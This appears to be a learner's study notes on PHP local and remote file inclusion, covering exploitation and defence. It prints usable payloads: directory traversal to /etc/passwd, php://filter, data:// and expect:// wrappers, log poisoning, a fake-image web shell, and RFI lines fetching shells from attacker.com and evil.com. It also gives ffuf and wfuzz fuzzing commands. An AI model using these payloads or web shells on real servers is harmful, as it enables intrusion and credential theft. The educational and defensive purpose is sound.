# PHP File Inclusion Vulnerabilities — Complete Cybersecurity Notes

## Introduction

File Inclusion vulnerabilities occur when a web application dynamically loads files without proper validation.

In PHP applications, this usually happens through functions like:

```php
include()
require()
include_once()
require_once()
```

Attackers can exploit insecure file inclusion to:

- Read sensitive files
- Execute malicious code
- Gain Remote Code Execution (RCE)
- Access configuration files
- Escalate privileges
- Compromise the entire server

File Inclusion vulnerabilities are one of the most important topics in web application security and penetration testing.

---

# Table of Contents

1. What is File Inclusion?
2. Types of File Inclusion
3. How PHP Include Functions Work
4. Local File Inclusion (LFI)
5. Remote File Inclusion (RFI)
6. Common Vulnerable Code
7. Real Attack Examples
8. LFI Exploitation Techniques
9. RFI Exploitation Techniques
10. Directory Traversal
11. Null Byte Injection
12. PHP Wrappers
13. Log Poisoning
14. File Upload + Inclusion
15. Detection Methodology
16. Manual Testing
17. Burp Suite Testing
18. Automation Tools
19. Prevention Techniques
20. Secure Coding Practices
21. Important Payloads
22. Real World Impact
23. Practice Labs
24. Conclusion

---

# 1. What is File Inclusion?

File Inclusion happens when a PHP application includes files based on user input without proper sanitization.

Example:

```php
<?php
$page = $_GET['page'];
include($page);
?>
```

User input controls which file gets included.

---

# 2. Types of File Inclusion

## Local File Inclusion (LFI)

The attacker includes files already present on the server.

Example:

```bash
?page=/etc/passwd
```

Purpose:
- Read sensitive files
- Access logs
- Obtain credentials
- Execute code via log poisoning

---

## Remote File Inclusion (RFI)

The attacker includes remote files hosted on another server.

Example:

```bash
?page=http://attacker.com/shell.txt
```

Purpose:
- Execute malicious PHP code remotely
- Gain server access

RFI requires:

```ini
allow_url_include = On
```

---

# 3. How PHP Include Functions Work

## include()

Includes a file.

```php
include("header.php");
```

If file missing:
- Warning generated
- Script continues

---

## require()

```php
require("config.php");
```

If file missing:
- Fatal error
- Script stops

---

## include_once()

Includes file only once.

---

## require_once()

Requires file only once.

---

# 4. Local File Inclusion (LFI)

## Vulnerable Example

```php
<?php
$file = $_GET['file'];
include("pages/" . $file);
?>
```

Attacker input:

```bash
?file=../../../../etc/passwd
```

---

## Directory Traversal

Attackers use:

```bash
../
```

to move outside intended directories.

Example:

```bash
../../../../etc/passwd
```

Linux sensitive files:
- `/etc/passwd`
- `/etc/shadow`
- `/var/log/apache2/access.log`

Windows:
- `C:\Windows\win.ini`

---

# 5. Remote File Inclusion (RFI)

## Vulnerable Code

```php
<?php
include($_GET['page']);
?>
```

Attacker:

```bash
?page=http://evil.com/shell.php
```

Remote shell gets executed on server.

---

# 6. Common Vulnerable Code Patterns

## Direct Inclusion

```php
include($_GET['page']);
```

---

## Dynamic Templates

```php
$template = $_GET['template'];
require("templates/$template");
```

---

## Language Files

```php
$lang = $_GET['lang'];
include("lang/" . $lang . ".php");
```

---

# 7. Real Attack Examples

## Reading /etc/passwd

```bash
?page=../../../../etc/passwd
```

Output:

```bash
root:x:0:0:root:/root:/bin/bash
```

---

## Reading PHP Config Files

```bash
?page=../../config.php
```

Can expose:
- Database credentials
- API keys
- Secrets

---

# 8. LFI Exploitation Techniques

## Basic Traversal

```bash
?page=../../../etc/passwd
```

---

## Deep Traversal

```bash
?page=../../../../../../../../etc/passwd
```

---

## URL Encoding

```bash
..%2f..%2f..%2fetc%2fpasswd
```

---

## Double Encoding

```bash
..%252f..%252fetc%252fpasswd
```

---

# 9. RFI Exploitation Techniques

## Remote Shell Inclusion

Attacker hosts:

```php
<?php system($_GET['cmd']); ?>
```

Victim:

```bash
?page=http://attacker.com/shell.php
```

Execute commands:

```bash
?page=http://attacker.com/shell.php&cmd=id
```

---

# 10. Directory Traversal

Directory traversal allows attackers to escape intended directories.

## Example

```bash
../../../
```

---

## Linux Paths

```bash
/etc/passwd
```

---

## Windows Paths

```bash
..\..\..\windows\win.ini
```

---

# 11. Null Byte Injection

Older PHP versions allowed bypassing extensions.

Example:

```bash
?page=../../etc/passwd%00
```

Application appends:

```php
.php
```

But `%00` terminates string.

Result:

```bash
/etc/passwd
```

Modern PHP versions patched this.

---

# 12. PHP Wrappers

PHP wrappers are extremely powerful in LFI exploitation.

---

## php://filter

Used to read PHP source code.

Example:

```bash
?page=php://filter/convert.base64-encode/resource=index.php
```

Returns Base64 encoded source.

Decode to read code.

---

## data:// Wrapper

```bash
?page=data://text/plain,<?php system($_GET['cmd']); ?>
```

---

## expect:// Wrapper

Can execute commands if enabled.

```bash
?page=expect://id
```

---

# 13. Log Poisoning

One of the most dangerous LFI exploitation methods.

---

## Step 1 — Inject PHP into Logs

Send request:

```http
GET /<?php system($_GET['cmd']); ?>
```

Stored in:
- Apache logs
- Nginx logs

---

## Step 2 — Include Log File

```bash
?page=/var/log/apache2/access.log
```

---

## Step 3 — Execute Commands

```bash
?page=/var/log/apache2/access.log&cmd=id
```

Result:
- Remote Code Execution

---

# 14. File Upload + Inclusion

## Scenario

1. Upload image containing PHP shell
2. Include uploaded file via LFI

---

## Fake Image Shell

```php
GIF89a
<?php system($_GET['cmd']); ?>
```

Saved as:

```bash
shell.jpg
```

Then include:

```bash
?page=uploads/shell.jpg
```

---

# 15. Detection Methodology

## Identify Parameters

Look for:

```bash
?page=
?file=
?template=
?lang=
?include=
```

---

## Test Traversal

```bash
../../../../etc/passwd
```

---

## Observe Responses

Indicators:
- File contents
- PHP warnings
- Error messages

---

# 16. Manual Testing

## Basic Payloads

```bash
?page=../../../../etc/passwd
```

```bash
?page=..\..\..\windows\win.ini
```

---

## Encoding Tests

```bash
..%2f
```

```bash
..%252f
```

---

# 17. Burp Suite Testing

Use:
- Repeater
- Intruder

---

## Repeater

Modify parameters manually.

---

## Intruder

Automate payload fuzzing.

Payload list:

```bash
../../../../etc/passwd
../../../../windows/win.ini
php://filter/convert.base64-encode/resource=index.php
```

---

# 18. Automation Tools

## ffuf

```bash
ffuf -u http://target/index.php?page=FUZZ -w payloads.txt
```

---

## wfuzz

```bash
wfuzz -c -w payloads.txt http://target/index.php?page=FUZZ
```

---

## Burp Suite

Used for:
- Interception
- Payload testing
- Automation

---

# 19. Prevention Techniques

## Avoid Dynamic Inclusion

BAD:

```php
include($_GET['page']);
```

---

## Use Whitelisting

GOOD:

```php
$allowed = ['home', 'about', 'contact'];

if(in_array($_GET['page'], $allowed)) {
    include($_GET['page'] . '.php');
}
```

---

## Disable Remote Inclusion

In `php.ini`:

```ini
allow_url_include = Off
allow_url_fopen = Off
```

---

## Input Validation

Validate:
- Paths
- Extensions
- Characters

---

## Use Absolute Paths

```php
include("/var/www/templates/home.php");
```

---

# 20. Secure Coding Practices

## Principle of Least Privilege

Web server should not access sensitive files unnecessarily.

---

## Disable Dangerous Wrappers

Disable unused PHP wrappers.

---

## Error Handling

Do not expose sensitive errors.

BAD:

```php
Warning: include(): Failed opening...
```

---

# 21. Important Payloads

## Linux

```bash
../../../../etc/passwd
```

---

## Windows

```bash
..\..\..\windows\win.ini
```

---

## PHP Source Disclosure

```bash
php://filter/convert.base64-encode/resource=index.php
```

---

## Log Poisoning

```bash
/var/log/apache2/access.log
```

---

## Remote Shell

```bash
http://attacker.com/shell.php
```

---

# 22. Real World Impact

Successful File Inclusion attacks can lead to:

- Credential theft
- Database compromise
- Remote Code Execution
- Server takeover
- Data breaches
- Lateral movement
- Web shell deployment

Severity:
- High to Critical

---

# 23. Practice Labs

## Platforms

### PortSwigger Web Security Academy

Excellent for:
- LFI
- Path traversal
- Advanced exploitation

---

### TryHackMe

Search for:
- LFI rooms
- Web exploitation labs

---

### Hack The Box

Practice real-world vulnerable machines.

---

### OWASP WebGoat

Deliberately vulnerable training app.

---

# 24. Conclusion

PHP File Inclusion vulnerabilities are among the most dangerous web application vulnerabilities because they often lead to:

- Sensitive file disclosure
- Authentication bypass
- Remote Code Execution
- Full server compromise

Understanding:
- LFI
- RFI
- Path traversal
- PHP wrappers
- Log poisoning
- Secure coding

is essential for:
- Penetration testers
- Bug bounty hunters
- Web developers
- Security researchers

Mastering file inclusion exploitation helps build strong foundational web security skills and improves understanding of how insecure input handling can compromise entire systems.

---

---

# 🚀 Repository Status

This repository will be continuously updated as I continue learning and exploring more advanced concepts in:

- Web Application Security
- PHP Exploitation
- File Inclusion Techniques
- LFI to RCE Chains
- Real-World Attack Scenarios
- Defensive Security Practices
- Bug Bounty Methodologies
- Advanced Payloads & Bypasses

Future updates may include:
- New exploitation techniques
- Real lab walkthroughs
- Practical examples
- Automation scripts
- Detection methods
- Advanced mitigation strategies

Stay tuned for more updates as this learning journey continues.

---
